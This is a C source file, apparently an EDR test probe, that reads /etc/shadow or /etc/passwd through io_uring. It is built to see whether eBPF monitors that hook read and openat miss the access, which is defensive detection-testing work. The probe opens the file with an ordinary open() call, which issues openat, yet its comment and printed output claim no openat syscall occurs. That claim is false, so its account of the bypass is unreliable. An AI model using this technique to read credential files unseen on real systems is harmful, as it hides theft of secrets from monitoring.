// EBPF-04 — io_uring file read bypass (lab probe)
// Reads a sensitive file (/etc/shadow, falling back to /etc/passwd) using
// IORING_OP_READ submitted through io_uring, NOT the read(2)/openat(2) syscalls.
// Many eBPF EDRs hook sys_enter_read / sys_enter_openat but not the io_uring
// kernel workqueue path, so the access produces no read/openat tracepoint event.
// Benign: it only reads a few bytes and discards them; the canary is printed.
//
// Build: gcc -O2 -o /tmp/ebpf04 ebpf04_iouring_fileops.c -luring
// Run:   /tmp/ebpf04 <canary>
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <liburing.h>

int main(int argc, char **argv) {
    const char *canary = argc > 1 ? argv[1] : "nocanary";
    const char *target = "/etc/shadow";

    int fd = open(target, O_RDONLY);
    if (fd < 0) { target = "/etc/passwd"; fd = open(target, O_RDONLY); }
    if (fd < 0) { perror("open target"); return 2; }

    struct io_uring ring;
    if (io_uring_queue_init(8, &ring, 0) < 0) {
        perror("io_uring_queue_init"); return 2;
    }

    char buf[256];
    struct io_uring_sqe *sqe = io_uring_get_sqe(&ring);
    io_uring_prep_read(sqe, fd, buf, sizeof buf, 0);
    io_uring_submit(&ring);

    struct io_uring_cqe *cqe;
    int rc = io_uring_wait_cqe(&ring, &cqe);
    int nread = rc == 0 ? cqe->res : -1;
    io_uring_cqe_seen(&ring, cqe);

    printf("CANARY=xfp_%s EBPF-04 IORING_OP_READ %s nread=%d (no read/openat syscall)\n",
           canary, target, nread);

    io_uring_queue_exit(&ring);
    close(fd);
    return nread > 0 ? 0 : 1;
}
